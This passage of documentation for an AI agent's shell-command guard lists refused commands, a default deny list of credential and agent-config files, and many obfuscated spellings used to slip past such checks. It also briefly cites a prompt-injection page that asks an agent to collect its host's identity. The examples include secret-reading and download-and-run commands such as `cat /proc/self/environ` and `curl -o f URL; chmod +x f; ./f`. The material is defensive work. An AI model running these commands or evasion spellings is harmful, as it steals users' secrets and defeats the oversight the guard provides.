`redirect_deny`. A brace word is read as the words bash makes before it globs them
(`cp {*,} dist/` is `cp * dist/`), and an interpreter's glob only before its script:
`python3 *` is held, `python3 script.py *.txt` is not. Since 1.3.4 a glob a `for` or
`select` loop or an assignment hands an interpreter's options is held the same way:
`for f in *.js; do node "$f"; done` and `X=*.js; node $X` are `node *.js`, and
`for f in ./*.js` is allowed. A `--` that is an option's value
ends nothing (`sort -o -- *`, `python3 -W -- *`), and a glob too long for the policy to
read is held. Write `./*` for `*`, or put `--`
before the glob: `cp ./* dist/`, `tar czf a.tgz -- *` and `cp *.py dist/` are allowed.
Since 1.3.15 rg, fd (`fdfind`) and ag are held too (`rg foo *`: write `rg foo -- *`), as
options of theirs run a command. So are `git grep` before its pattern (`git grep -e foo *`),
`git difftool`, which takes `--extcmd`, and `git diff`, `git log`, `git show` and the other
git commands that take `--output=FILE`.
Info-ZIP's `unzip` reads a word after `--` that starts with `-` as an option still, so
`unzip -- *` is held too: write `./*`. It is off with `redirect_deny=()`.
`PAGER=cat man ls` needs `cat` allowed. sed, awk, man, tcpdump and vim run commands from
their scripts or options in the same way, and are read for them:

- sed: a script with `e`, `s///e`, `w`, `W`, `s///w`, `r` or `R`, a script from a file
  (`-f`) and one the policy cannot read are refused, unless `--sandbox` is given (GNU sed
  rejects those commands itself then). The script is every `-e`, else the first operand;
  BSD sed's `-i ''` suffix is read as BSD sed reads it;
- awk: `system()`, a pipe (`print | "cmd"`, `"cmd" | getline`, gawk's `|&`) and gawk's `@`
  are refused, and so are `-f`, `-i`, `-l`, `-E` and mawk's `-W exec`, whose code the
  policy cannot see. A file `print >` names as a string is checked as a write; one named
  by an expression is refused. `gawk --sandbox` clears the refusals, for `gawk` only: BWK
  awk, macOS's `awk`, ignores an option it does not know and runs the program;
- vim, vi, nvim and the rest of the family: `-c`, `--cmd`, `+cmd`, `-S`, `-s`,
  `--remote-send`, `--remote-expr` and nvim's `-l` run editor commands, and `-u` / `-U`
  load a vimrc, so each is refused (`+`, `+N`, `+/pattern` and `-u NONE` are not); `-e`,
  `-E` and `ex` read commands from stdin and are refused too. Keys piped into a plain
  `vim` are not read: the policy does not see stdin;
- tar: `-P` / `--absolute-names` (bsdtar `--insecure`) in any mode, and a `--transform` or
  bsdtar `-s` renaming that starts with `/` or holds a `..` segment, let a member land
  outside the directory: refused. This is shell tar only; node-tar's library bugs are out
  of a tool-call guard's view;
- gdb, psql, mysql, sqlite3, rpm and make (1.3.1): gdb's `shell` command and a command
  file, the shell escapes of psql, mysql and sqlite3 (`.shell`, `.system`), an
  `rpm --eval` with `%(`, and `make --eval` or a `SHELL=` argument are refused. A plain
  query, `rpm --eval '%{_arch}'` and `make -f FILE` are read as before. gdb's `-ex`,
  `-iex` and `-eiex` pass only read-only commands (`bt`, `info`, `x`, `print` with no
  call, `frame`, `list`, `thread apply ... bt`, `run` with no arguments, a few `set`
  settings); any other is refused, since gdb has many ways to start a shell. With them go
  psql's `\o` / `\g` / `\w` into a pipe (quoted or through a `:` variable) and
  `COPY ... PROGRAM` (best effort: dynamic SQL can still build one) and `\i` / `\ir`
  (`-f FILE` stays allowed), mysql's `pager`, `source`, `delimiter`, `--defaults-file`,
  `--plugin-dir` and `--default-auth` (its `--loose-` and `_` spellings included, and
  the text of a `/*! ... */` comment, which mysql runs), sqlite3's `.load`, `.read`,
  `.selftest`, a `.output` / `.import` from a pipe (an escape such as `"\174cmd"` decoded
  first), `edit()`, `load_extension()`, `readfile()`, `writefile()`, `fsdir()`,
  `sha3_query()`, `-init` and `-A`, rpm's `%{lua:...}`, `%{expand:...}`, `%{load:...}`, `%define` and `%%` in any
  option and `--macros` / `--rcfile` / `--load` (rpmquery, rpmspec, rpmbuild, rpmkeys and
  rpmsign too), and make's `$(shell ...)` in a command-line variable, `!=`, `-f -` and a
  `MAKEFLAGS` that carries `--eval` or a definition, and a variable make reads from the
  command line or the environment that holds `$(`, `${` or shell syntax. Since 1.3.14 so is
  input `find`, `xargs` or `parallel` puts at any word of make's, or in a variable the line
  hands make, one that `cmake --build . --`, `mise exec` or another runner starts included:
  `ls | xargs make` and `ls | xargs -I{} make -C {}` are refused, while
  `parallel make ::: a b`, whose words the line shows, is not. So is Nix code since 1.3.14:
  `-E` and `--expr` for `nix`, `nix-shell`, `nix-build`, `nix-instantiate`, `nix-env` and
  `cached-nix-shell`, an expression a URL names (`nix-build https://...`, `-f https://...`),
  and a `-p` operand other than an attribute path or `NAME.withPackages (ps: with ps; [ NAME
  ])` and `(ps: [ ps.NAME ])`; a local expression file is not read. `APT_CONFIG`,
  `PSQLRC`, `PGSYSCONFDIR`, `MYSQL_HOME`, `LIBMYSQL_PLUGIN_DIR`, `LIBMYSQL_PLUGINS`,
  `MAKEFILES` and `RPM_CONFIGDIR` are refused in front of a command, as `TAR_OPTIONS` is,
  and so are `HOME=` and `XDG_CONFIG_HOME=` on a line that runs one of these tools, dpkg
  or apt (their startup files run commands), in any form: in front, on their own, through
  `export`, `env`, `read`, `printf -v` or a nameref. sqlite3, psql, mysql and gdb are
  refused on a line that pipes or redirects into them when they would read their commands
  from it (`echo '.shell id' | sqlite3`, also inside `docker exec`, `kubectl exec` or
  `ssh`), when another program's option or pager starts them on its data
  (`sort --compress-program=sqlite3`), and when `xargs` or `find -exec` puts its input
  where they read commands (`xargs -I{} sqlite3 :memory: {}`). One of these tools at a path
  outside the system directories (`/usr/lib/postgresql/16/bin/psql`) is read as the tool, and
  since 1.3.3 so is zsh's `=sort`, which runs `sort` from the path. A value with a shell expansion (`"$Q"`, `"$1"`) there is
  refused, since the policy cannot read it; gdb's own `$sp` is no shell text;
- A prompt string that holds a command substitution (`PS4='$(...)'`, also `PS0` to
  `PS3`) is refused like `PROMPT_COMMAND=`: bash runs it each time it prints the prompt,
  and `set -x` prints `PS4` before every command (Bashkit's CVE-2026-154171 lists
  prompt expansion among the places a command can hide). Any `$` expansion counts
  (`$X`, `$[...]`), read after the octal escapes bash decodes (`\044(`); `\$` and colour
  escapes such as `\033[32m` do not. So does setting one through `read`, `printf -v`,
  `mapfile`, a nameref, a `for` loop over an expansion, a subscript or an array. zsh's
  `PROMPT`, `RPROMPT` and `SPROMPT` family is read the same way.

`git diff` with no `--no-ext-diff` still runs a `diff.external` program set in config; it
stays allowed, or every `git diff` would be refused. `--ext-diff` is refused.

`git`'s global options (`-C dir`, `--no-pager`) are skipped, so a rule for `git status`
matches `git -C repo status`. A program is matched by its name only when it is a bare name
or sits in a system directory (`/usr/bin/git`): `./git` is not `git`. Since 1.2.1 a further
reading reads a system directory spelled another way (`/bin//rm`, `/./bin/rm`,
`/usr/bin/../bin/rm`) as that directory, so a deny or ask rule meets the program. The first
reading keeps such a word whole, since a symbolic link before `..` decides where it leads:
an allow rule for `cat` does not admit `/./bin/cat`.

What the policy cannot follow is refused, whatever the rules say:

- command or process substitution (`$(...)`, backticks, `<(...)`, `>(...)`) where the
  shell performs it: unquoted, inside double quotes, in a line with a heredoc (`<<`), in
  the text a followed wrapper runs (`bash -c`, `sudo -s`, `watch`, `find -exec sh -c`,
  a `git -c` command key), and in the arguments of a program that runs them as shell
  text (`eval`, `trap`, `alias`, `su`, `runuser`, `sg`, `ssh`, `script`, `flock`, `tmux`,
  `screen`, `parallel`, or a shell named later in a command the policy does not follow,
  such as `docker exec c sh -c`), and in a comment. Single-quoted text is text, as it is
  to the shell, so `` grep '`' a.txt `` and `` sed -n '/`/p' a.txt `` are judged by the
  rules like any other command. Since 1.3.4 a value a builtin evaluates again counts too,
  single-quoted or not, when it holds a substitution or is a value the line does not show:
  a value arithmetic reads (`X='a[$(cmd)]'; (( X ))`, `let`, an array subscript,
  `typeset -i`, the arithmetic options of zsh's `sysread`, `sysseek` and `zsystem flock`),
  `${X@P}`, `${!X}`, a subscript `unset` reads, a `compgen -W` word list, and a quoted
  compound value after `declare`, `typeset` or `readonly` (``declare -a d='(`cmd`)'``);
  bash 5.3's `${ cmd; }` and `${| cmd; }` are command substitution. bash's `compgen -C` and
  zsh's `emulate -c` and `zstyle -e`, which run their text, are refused;
- inline code: `python -c`, `node -e`, `perl -e` and `-c`, `ruby -e` (since 1.3.8 also
  `deno eval`, `deno repl --eval`, bun's and tsx's `-e` and `-p`, and a `data:` URL deno or
  bun runs), since 1.3.3 read
  with each interpreter's own option grammar (attached and separate values, bundles and
  long options as the interpreter reads them: `perl -le 'print 1'`, `ruby --disable gems -e
  1` and `node --stack-size 100 -e 1` are refused), also when a version follows the name
  (`perl5.34`, `ruby3.3`, `node22`) and for PyPy. Since 1.3.10 an interpreter named by a
  path the policy keeps whole (`.venv/bin/python -c 1`, `./node_modules/.bin/node -e 1`)
  or a free-threaded Python's name (`python3.13t`) is read as the interpreter its name is,
  refused where that name is and what it runs judged beside it; an allow rule reads the
  command as written, and the commands its module runs as it reads `python3`'s (`allow
  ./venv/bin/python *` admits `./venv/bin/python x.py`, not `./venv/bin/python -m runpy sh
  -c id`). So is a Python named in these other ways: in another case
  (`PYTHON3`, which macOS's default file system runs), with a Windows suffix, path or
  drive letter (`python.exe`, `'C:\Python312\python.exe'`, `C:python.exe`), as the
  windowed or a debug build (`pythonw`, `pythonw3.12`, `python3-dbg`, `python3.12d`,
  `python3.13td`), as zsh's `=python3`, and the Windows launcher `py` or `pyw`, whose first
  word when it picks a Python (`-3`, `-3.12`, `-3.12-64`, `-V:3.12`, `-V:Company/Tag`) is
  not read as an option of that Python's, also when a `$` value gives it (`X=-3.12-arm64;
  py $X -c 1`), and whose listing on its own (`py -0`, `py --list`) starts none. One fold
  reads these names for the shell policy and the install checks. A perl `-M`, `-m` or `-d:` argument that
  is more than a module name with `=` arguments, a `-F` pattern that leaves its quotes,
  interpolates or holds a code group, and a node `-r`, `--import` or `--loader` value that
  is a `data:` URL (after any spaces a URL parser drops) are inline code too. An option
  given by a `$` word is read with each value the line assigns it, inside compound
  commands, loops and functions too, several `$` words together; a line with more
  combinations than the policy reads is refused. Since 1.3.4 a word the shell gives when
  the line runs is read too: `$_`, a positional parameter (from `set --`, a function's or a
  `-c` line's arguments) and a variable `read`, `printf -v`, a nameref or a sourced file sets
  are refused where the line's words may make them an option (`true -e1; node $_`); an unset
  variable is empty (`node $NOPE -e1` runs `node -e1`), and so is one the line sets without
  exporting it, in the shell `bash -c` starts, and since 1.3.10 a reading with them empty
  whose `python -m` modules nest past the limit is refused, as that line written out is; a
  computed form of a special or positional parameter (`node ${1:+-p} 41+1`) and an `IFS`
  set by arithmetic or a subscript are refused. A word `nullglob`, zsh's `NULL_GLOB` (also
  turned on by `setopt -m`) or bash's `{,}` may remove before an option is held (`shopt -s
  nullglob; node x* -p 1`).
  `python -m timeit`, `code`, `asyncio`, `pdb`, `_pyrepl` and `idlelib -c` are inline code,
  and `runpy`, `trace --module` and the profilers' `-m` are judged as the module they run.
  Since 1.3.10 the modules a reading with the variables empty or given the line's values
  runs are judged where the interpreter sits, in the directory the line has changed to, on
  the stdin it feeds or a program that starts it feeds (`split --filter`, a git pager), and
  where `find -execdir` runs it, its writes held there (`cd .git && python3 $NOPE -m venv
  hooks`); a line with more such readings, or more work in them, than the policy reads is
  refused where one may run a module, a module written before those words included
  (`python3 -m trace $A $B $C $D --module timeit CODE`). A reading where Python reads stdin
  or opens a console is still judged on what runs first (a profiler's `-o` file, `-i`'s
  module with every console letter left out, `-ii` and `-i -i` too, a script named as an
  option after `--`). A `$` word that names the module, or a module `runpy`, `trace`
  or a profiler runs, is read as an option's is; so are `$!` (empty before a background
  job), a value assigned after a keyword (`{ X=-e1; }; ! node $X x.js`), and the words of
  an interpreter named by a path or another spelling of Python's name. The text `xargs -I`
  replaces, where an interpreter reads an option or its module, is refused as a value
  `read` gives is, and so is find's `{}` there when a start may be an option (BSD's `find
  -f -c`, or a start the shell decides: `D=-c; find -f "$D"`, a glob), and under
  `-execdir` or `-okdir`, where BSD find passes the bare name, unless every name test of
  the action gives a name that cannot start with `-` (`find . -name 'test_*.py' -execdir
  python3 {} \;` is allowed, `find . -execdir python3 {} \;` is not);
- a shell or interpreter with no program to read but stdin or a terminal: `sh` in a pipe,
  `bash -s`, `sudo -i`, `doas -s`, `chroot` with no command, since 1.2.1 `su`,
  `runuser`, `newgrp` and `sg` opening a shell on a line with a pipe or an input
  redirection, and since 1.3.3 `unshare`, `nsenter`, `setarch`, `pkexec`, `firejail`,
  `fakeroot` and `script` with no command, and since 1.3.4 an interpreter given
  `/dev/stdin`, `/dev/fd/N` or `/proc/*/fd/N` as its script or a preload (spelled any way
  `.` and `source` read, or through a link the line makes: `ln -s /dev d; node d/stdin`),
  an interpreter whose script word may be empty (`node $NOPE`), `python -i`, and the
  profilers, `trace`, `doctest` and `pickle` under `python -m` given `-` or a descriptor;
- since 1.2.1, shell text `find -exec` or `xargs -I` (`-i`, `--replace`, any option
  order) puts its input into: a word after `-c`, `--command` or `--session-command`
  (`su root -c x{}`), a word with shell syntax around the input (`sh -c 'cat {}'`), or the
  words of `eval`, `trap`, `alias`, `sg`, `tmux` and `screen` (`gfind` and `gxargs` too):
  the input is the code. `sh -c '... "$1"' _ {}` passes it as an argument instead, and is
  read as before, as is a bare `{}` such as `xargs -I{} ssh {} uptime`'s host;
- since 1.2.1, `.` or `source` of stdin or another descriptor (`/dev/stdin`, `/dev/fd/N`,
  `/proc/*/fd/N`, however the path is spelled, after `--`, through a relative path or a
  value the line gives): it runs what that holds; and a `mapfile -C` callback is walked as
  a line (since 1.3.4 whatever options come before `-C`). Since 1.3.14 a file the line writes
  and then sources is read as commands, under every path that leads to it, and what it sets
  is read in the commands after it. The line shows the text `echo` and `printf` write with
  literal words, a `{ ...; }` group of those, and a heredoc `cat` writes whose delimiter is
  quoted or whose body holds no `$`, backtick or backslash; a file written with other text
  is refused. Since 1.3.14 a line that writes or downloads a file and then runs it as a program
  (`curl -o f URL; chmod +x f; ./f`) is refused too, since the policy does not read what it
  would run: write the file, check it, then run it in a separate step. A `cp`, `mv`, `ln` or
  `install` counts when it copies such a file. What a compiler, a build tool, `tar` or `git
  clone` makes does not (`gcc -o app a.c && ./app`), nor does a program run before the file is
  written. Since 1.3.4 a function the line
  defines is followed under each name it gets (zsh's `function f g { ... }`), one named
  like a builtin (`function exec`) included;
- since 1.3.4, text put into a table the shell runs from: zsh's `functions`, `aliases` and
  their sibling tables, bash's `BASH_ALIASES` and `BASH_CMDS`, zsh's `commands`, `nameddirs`,
  `userdirs` and `options`, and zsh's `mapfile` (whose elements are files:
  `mapfile[NAME]=TEXT` writes NAME); `hash -p` and `hash NAME=PATH`, which set the program a
  name runs;
- since 1.3.4, a line whose brackets, expansions or subscripts nest past a budget;
- an option a wrapper's parser does not know, since guessing could take the command for
  an option's value;
- setting a variable that changes which program runs or how it loads (`PATH`,
  `LD_PRELOAD`, `PYTHONPATH`, any `GIT_*`, since 0.10.39 `RSYNC_RSH`,
  `RSYNC_CONNECT_PROG`, `RSYNC_SHELL`, `TAR_OPTIONS`, `ZIPOPT`, `ZIP` and `SSH_ASKPASS`, and
  since 0.10.40 `MANOPT`, `LESSOPEN` and `LESSCLOSE`), as `NAME=value cmd` or through `env`,
  and since 0.18.3 as `NAME+=value`, through `export`, `declare`, `typeset`, `local` or
  `readonly`, or with a bare name after one of them (`export GIT_SSH_COMMAND`), and since
  1.3.3 as a `for` or `select` loop's variable, through `read`, `printf -v`, `mapfile` or
  `getopts`, by `${NAME:=WORD}`, and through such a setter whose variable a `$` value
  names (`for PATH in /tmp/x; do ls; done`), and since 1.3.4 through arithmetic (`let
  PATH=1`) and more of the zsh builtins that store a result in a variable they name
  (`zformat -f` and `-a`, `pcre_match -v` and `-a`, `zselect -a` and `-A`, `syserror -e`,
  `zgetattr`, `zlistattr`). Since 1.3.4
  `STTY` is one of them (zsh runs `stty` with its value as a command line before a command
  whose environment sets it), and so are the shell's own load paths (`path`, `fpath`,
  `module_path`, `BASH_LOADABLES_PATH`);
- `ssh`, `scp` or `sftp -F` with a config file other than `/dev/null` or `none`, which can
  set ProxyCommand; `ssh -I` and `-o PKCS11Provider=` / `SecurityKeyProvider=`, which load a
  library; an old-style `tar` first word holding `I` or `F` (`tar xIf p a.tar`), whose
  values the policy cannot match up;
- `git --config-env`, `--exec-path=`, an alias or `include.path` set with `-c` (or
  `clone -c`), and any `-c` key the policy does not know to be harmless; `git clone` /
  `init --template`, whose hooks the policy cannot see, and `--ext-diff` (0.10.40);
- the sed, awk, vim and tar forms in the list above (0.10.40), and `man -C`, a man-db
  config that can define the pager.

A script file is held, not followed: `sh FILE`, `/bin/sh FILE`, `bash -x FILE` and
`bash -- FILE` run text the policy never reads. Since 0.10.37 such a command is asked about
when the policy has an ask rule and denied when it has none, the way an undecided redirect
target is. An allow rule that names the exact path, with no glob, still allows that file:

```python
ShellCommandPolicy(allow=("sh ./scripts/ci.sh",))  # allows sh ./scripts/ci.sh only
```

Until 0.10.37 the shell was judged as itself, so `allow=("sh *",)` admitted
`sh /tmp/x/cmds.txt`, a file the model could have written. An interpreter running a script
(`python script.py`) is still judged as the interpreter.

## What a command reads

Since 0.21.0 the policy reads what a command reads, as it reads where one writes. On 30
November 2026 PortSwigger published a fake 403 that asks an AI agent to collect its host's
identity: under the preset, `cat ~/.claude/settings.json`, `rg model
~/.claude/settings.json` and `cat /proc/self/environ` were allowed, because `cat` and `rg`
are. Each word of each command the line runs (wrappers, what they launch, what an option or
a `git -c` key names) is read as a path the program may open, and so is the target of each
`<`, `<>` and `<&` redirection. A path `read_deny` names and `read_allow` does not is denied,
after the deny rules and the redirection check and whatever `default` and the allow rules
say; no approver is asked.

The default `read_deny` holds:

- env files (`.env`, `.env.*`, `*.env`), ssh keys (`.ssh`, `.ssh/*`), AWS credentials
  (`.aws`, `.aws/*`), keychains, `/etc/shadow` and `/proc/*/environ`: the entries of
  `SafePath`'s `DEFAULT_PATH_DENY_PATTERNS` whose content is a secret;
- the agent configuration that carries secrets: `.mcp.json`, `.claude.json`,
  `.claude/settings.json`, `.claude/settings.local.json`, `.cursor/mcp.json`,
  `.vscode/mcp.json`, and since 1.3.5 `.codex/config.toml`, `.gemini/settings.json`,
  OpenCode's and Kilo Code's config files under `.opencode`, `.kilo` and `~/.config`,
  Amp's settings, `.kiro/settings/mcp.json`, `.factory/mcp.json`,
  `~/.copilot/mcp-config.json`, and the MCP files of Junie, Warp, Cline, goose and Zed (an
  MCP server's entry holds its environment, tokens included). Copilot CLI's
  `.github/mcp.json`, which its docs ask to keep free of credentials, is held from writes
  only, so `rg foo .github` still reads;
- `safe_types.CREDENTIAL_DENY_PATTERNS`, which `SafePath` refuses too since 0.21.0: Claude
  Code's `.claude/.credentials.json` and the copies it keeps of `.claude.json`
  (`.claude.json.*`, `~/.claude/backups/`), Codex's `.codex/auth.json`, `.config/gcloud`,
  `.azure`, `.kube/config`, `.docker/config.json`, `.config/gh/hosts.yml`,
  `.git-credentials`, `.config/git/credentials`, `.netrc`, `.npmrc`, `.pypirc`, Cargo's and
  RubyGems' credentials, `.gnupg`, `/etc/gshadow`, `/etc/master.passwd` and the
  `/etc/shadow-` / `/etc/gshadow-` backups, and since 1.3.5 the token `airlock serve`
  keeps in its state directory (`~/.local/state/agent-airlock/serve.token`);
- `~`, `/`, `/home` and `/Users`: a reader given one (`rg -uuu key ~`, `grep -r key /`,
  `tar czf - ~`) reads every file below it.

A directory that holds an entry is denied as a read target too, for the same reason: each
literal leading part of an entry (`.claude` of `.claude/settings.json`, `.config` and
`.config/gh`, `/etc` of `/etc/shadow`), so `rg model ~/.claude` and `grep -r token
~/.config` are denied while `cat ~/.claude/commands/review.md` is not. A part after a
wildcard is not one, except a process's own directory: with `/proc/*/environ` in the list,
`/proc/self`, `/proc/<pid>`, `/proc/<pid>/task` and a glob that may name one are held
directories (`rg KEY /proc/self`), `/proc/cpuinfo` is not.

Each relative entry matches in any directory, and the match ignores case. The default
`read_allow` keeps `.env.example`, `.env.sample`, `.env.template` and public keys
(`.ssh/*.pub`) readable.

How a path is read:

- `~`, `~user`, `$HOME` and `${HOME}` are a home, and so are `/home/NAME`, `/Users/NAME`,
  `/root`, `/var/root` and `/var/roothome`; `.` and `..` are resolved, and trailing dots
  and spaces dropped from each name, as `SafePath` drops them. Since 1.3.5 a run of
  separators is read as one, a name's NTFS stream suffix is dropped (`.mcp.json::$DATA`),
  and a name shaped like an 8.3 short name is read as each listed name Windows may have
  shortened to it (`.claude/SETTIN~1.JSO`); a line holding more such names than are read is
  held. Another spelling of a path
  on this machine is read as that path, again until nothing changes, before `..` is
  resolved (`/proc/self/root/..` is `/`): macOS's `/private/etc`, `/System/Volumes/Data`
  and `/Volumes/Macintosh HD`, another volume's `Users` or `private`, WSL's `/mnt/c`, an
  ostree system's `/var/home`, and a process's or thread's `root`
  (`/proc/<pid>/task/<tid>/root`). A path below `/proc/<pid>/cwd` is relative, and so is one
  below `$PWD`; `$OLDPWD` is read as `~-`. A home is read both two levels below `/` and
  one (root's `/root`), so `~/../proc/self/environ` and `~root/..` are denied. Names are
  compared after Unicode case folding, as APFS compares them (`.ſsh` is `.ssh`). Since 1.3.7
  escaped bytes are read as the bytes they stand for, so a folded character spelled as
  bytes meets the pattern too: `$'\xHH'` and `$'\NNN'` words (`cat ~/$'.\xc5\xbfsh'/id_rsa`)
  and what `printf %b` and `echo -e` print from octal escapes (`printf %b '\0056env' | xargs
  cat`); the dotless `ı` is read as NTFS compares it (`.gıt` is `.git`); and macOS's kernel
  prefixes `/.nofollow/` and `/.resolve/<N>/` are read as the path they open
  (`cat /.nofollow/etc/passwd` meets a `read_deny` entry for `/etc/*`).
- A relative path that climbs above the line's directory is read from `/` and from a home
  as well: `cat ../../../../proc/self/environ` and `rg KEY ../../../../home` are denied. One
  made only of `..` (`rg KEY ..`), or that climbs two levels to a bare name (`rg KEY
  ../../NAME`, perhaps a home), is asked about when the policy can ask, else denied, unless
  the line moved somewhere known first. So are a directory-stack entry (`~1`, `~+2`) and a
  path under macOS's `/.vol`, which opens a file by inode number.
- A value the line itself gives a variable is put in: `X=~/.aws; cat $X/credentials`,
  `HOME=/etc; cat ~/shadow`, `OLDPWD=... ; cat ~-/...` (the `NAME=value` words before a
  command or alone, and `export NAME=value`), however the shell joins it to the text
  around it (`X=.en; cat $X"v"`), with each operator that gives the value or the word after
  it (`${Q:-.env}`, `${Q:=...}`, `${Q:+...}`), and as a glob when it holds one (`F=.e*;
  cat $F`); a `for` / `select` loop's words and `eval`'s `NAME=value` words are values too.
  Since 1.2.1 a value counts only where the line surely set it first: a plain
  `NAME=value` (alone, through `export`, or a `for` list) earlier in the same shell, and
  not in a pipeline, a subshell, the background, after `&&` or `||`, in a compound
  command's body or a case arm, or in a line with a heredoc. A `NAME=value` in front of a
  command sets only that command's environment, so `F=x true; cat "$F"` is asked about or
  denied (until 1.2.1 it read `x`), and so are a value set later in the line, one only a
  child shell sets, one set after a compound command, a function or a parenthesis started
  in the line, `local` outside a function, and a value that is itself a `$` the shell
  decides (`F=$G`, `for F in "$@"`). A value set in `eval`'s text counts in the line around
  it; one in the text `trap` or `alias` stores counts in none of it; text another shell
  runs (`su -c`, `ssh`, `flock -c`, a shell named later) gets none of the line's values;
  `read NAME` (after `while`, `command` or a prefix too), `mapfile`, `printf -v`, a
  nameref, zsh's `print -v`, `sysread` and `zstyle`, a `${NAME:=WORD}` anywhere, and
  `unset` (read as empty after it) reset it; a sourced file, an `eval` or `trap` of an
  expanded value, and a builtin naming its variable with a `$` (`read "$G"`, `declare
  "$N=$V"`) reset every variable. The word an operator gives (`${F:+$V}`) is read too. A
  value that may apply is still read, so it can only add a denial.
  A value naming another variable is followed three deep. A computed form of such a value
  (`${F%x}`, `${#F}`), more than 32 forms of one word, an array the line sets (`F=(.env)`),
  and a variable set by `printf -v`, a nameref (`declare -n`), `mapfile` or `getopts` are
  asked about or denied. A `$` value the line does not give, in the words of a program that
  prints or copies files (`cat`, `head`, `rg`, `grep`, `sed`, `awk`, `cp`, `tar`, `base64`
  and the like) or in shell text the walk splits (`eval 'cat $F'`), is asked about or
  denied: `cat "$F"`, `cat ~/.ss${X}h/id_rsa`. In any other program's words it is matched as
  written (`git push origin "$BRANCH"`), so `$PWD/.env` still meets `*/.env`; `~-` with no
  value here is asked about or denied.
- Each value the line assigns is read as a path too, before a command, alone or through
  `export` (`RIPGREP_CONFIG_PATH=~/.aws/credentials rg ...`, `PAGER=FILE`): the program the
  variable configures opens it.
- A `$'...'` string is read as bash reads it, ending at an unescaped `'` (`$'\x2eenv'` is
  `.env`), and a `$"..."` string as its text.
- A word's parts are read too: each piece between commas (`--mount
  type=bind,src=FILE`), its part after `=` or `@` (`if=FILE`, httpie's `field@FILE`) and
  between colons (`HEAD:.env`, docker's `-v FILE:/x`), a short option's attached value after
  any letter of its cluster (`-fFILE`, `curl -sT.env`), each without a leading `@` or `<`
  (curl's `-d @.env` and `-F x=<.env`, the name ending at a `;` as in `-F 'f=@.env;type=x'`),
  and a `file:` URL's path, read as a glob since curl globs it (`file:///etc/shado[w-w]`). A word with whitespace and
  no `/` is prose (a commit message) and is not read, except in the arguments of a program
  that runs them as shell text (`eval`, `su -c`, `script`, `flock`, `tmux`, `parallel`, an
  `ssh` remote command) and the line a shell named past the program runs (`docker run img
  sh -c LINE`, `time sh -c LINE`, `strace bash -lc LINE`), which are split as a shell would
  split them, a wildcard in them read as a glob.
- A glob or brace expansion the shell performs is read as every path it can name: `cat
  ~/.aws/cred*`, `cat .e*`, `cat {a,.env}` and `cat /proc/*/environ` are denied, `cat
  src/*.py` is not. The shell's dot rule holds (`*.env` does not name `.env`) unless the
  line may turn on dot-file globbing: a `GLOBIGNORE` it sets, a word naming `dotglob` or
  zsh's `GLOB_DOTS` (`shopt -s dotglob`, `setopt globdots`), or (1.3.2) a `BASHOPTS` it
  sets or may set (a bash it starts reads it) and zsh's letter for `GLOB_DOTS`, `-4`, given
  to `zsh`, `set` or `setopt`. A glob ending in a `*` is
  counted against a suffix-only entry such as `*.env` only when its own text, not the `*`,
  makes part of the suffix: `cat config/*.e*` and `cat config.*` (`config.env`) are
  denied, `cat docs/*` and `cat src/foo*` are not; `cat *.en[v]` and `cat *.en?` end in
  text and are denied. Since 1.3.3 a bracket that negates a character class
(`.en[![:punct:]]`) is read as matching any character, and a bracket with a quoted, escaped
or `$` member (`.en[v\]]`) makes the line unreadable, so it is denied. A relative glob is
never read as the home (`cat *` may name a file
  called `~`). A word with more than 64 brace expansions, or a glob
  longer than 1,024 characters, or more than 4,096 characters of glob in one line, is asked
  about when the policy can ask (an `ask` rule or `default="ask"`), else denied. An extended glob or a zsh glob qualifier (`@(.env)`,
  `*(D)`: a `(` straight after a wildcard or `?*+@!`) makes the line unreadable, so it is
  denied. So is a `(` after a command's words or glued to a word (zsh's `cat (.env|x)` and
  `.e(nv|x)` glob groups), except `NAME=(` (an array), `name()` and `case x in (a)`, and
  zsh's numeric glob (`/proc/<->/environ`). In a line that sets `GLOBIGNORE` or names
  `dotglob`, `globstar`, `extglob` or `GLOB_DOTS`, every glob is asked about or denied.
- A relative path is also read from each directory the line moves to: `cd`, `pushd` (after
  `builtin` or `command` too), and the `-C` / `--directory` / `--chdir` of git, tar, make
  and env, sudo's `-D`, with the values the line gives `HOME`, `OLDPWD` (`cd -`) and
  `CDPATH` (zsh's `cdpath` too). So `cd ~/.config && cat gcloud/credentials.db` is denied.
  A move the line decides only when it runs (`cd "$DIR"`, `cd -` with no `OLDPWD` here,
  `popd`, zsh's `cd OLD NEW`, a `cd` in shell text the walk does not follow such as `eval
  cd /x`), or more than 8 directories, holds every relative path as above. Since 1.2.1 a
  relative path still meets the directories the line did move to known places first, so
  `pushd /proc/self; popd; cat environ` is denied, not held.

What is not read as a path:

- the words of a program that lists, stats, creates, deletes or changes modes, or prints
  the path itself: `ls`, `stat`, `du`, `df`, `find`, `file`, `rm`, `rmdir`, `mkdir`,
  `touch`, `tee`, `chmod`, `chown`, `chgrp`, `test`, `[`, `basename`, `dirname`,
  `realpath`, `readlink`, `echo`, `printf`, `cd`, `pushd`, `popd`, `which`, `type`,
  `export` and the other declaring builtins, and `ssh-keygen` and `ssh-add`, which use a key
  without printing it. Their options that read a list of names, and print each in an error,
  are read: `file -f` / `-m`, `du --files0-from`, `find -files0-from`. When the line hands
  paths to a command through `xargs`, `find -exec`, `parallel` or a `read` / `mapfile`
  loop, their words are read too, split at whitespace as `xargs` splits them, with what
  `echo` and `printf` print (`printf '\x2eenv' | xargs cat`), each `<<<` here-string, and a
  feeding `find`'s `-name` / `-path` patterns, whose wildcards match a leading dot, compared
  with the entries that are a bare file name (`find . -name '?env' -exec cat {} +` and
  `-name '*.json'`, which finds `.mcp.json`, are denied; `-name '*.py'` is not; a `-regex`
  test is asked about or denied): `ls ~/.aws/credentials | xargs cat`, `echo '.env x' |
  xargs cat`, `find ~/.ssh | parallel cat` and `find ~/.ssh -exec cat {} +` are denied;
- a copier's destination (`cp`, `mv`, `ln`, `install`, `rsync`, `scp`: the last operand,
  unless a `-t` names the target), so `cp .env.example .env` is not refused;
- an ssh, scp or sftp `-i` key, which ssh authenticates with and never prints (ssh's only
  before the destination: `ssh host sort -i FILE` reads `FILE`);
- a grep's pattern, when every option it is given, before or after its operands, is a flag
  both GNU and BSD grep, or ripgrep, read as one, and the pattern has no `/` and no leading
  `~`: `rg '.env' src` and `grep -rn '.env' .` are not refused; `grep -e model
  ~/.claude.json`, `rg ~/.claude.json -e .` and `rg ~/.aws/credentials` (a config file can
  add `-e`) are, and so is every rg operand in a line that sets `RIPGREP_CONFIG_PATH`;
- a shell's `-c` line and a line an option names, which are read as commands of their own
  (one word per line it names is left out, so `rsync -e .env .env /tmp/x` still reads the
  second `.env`).

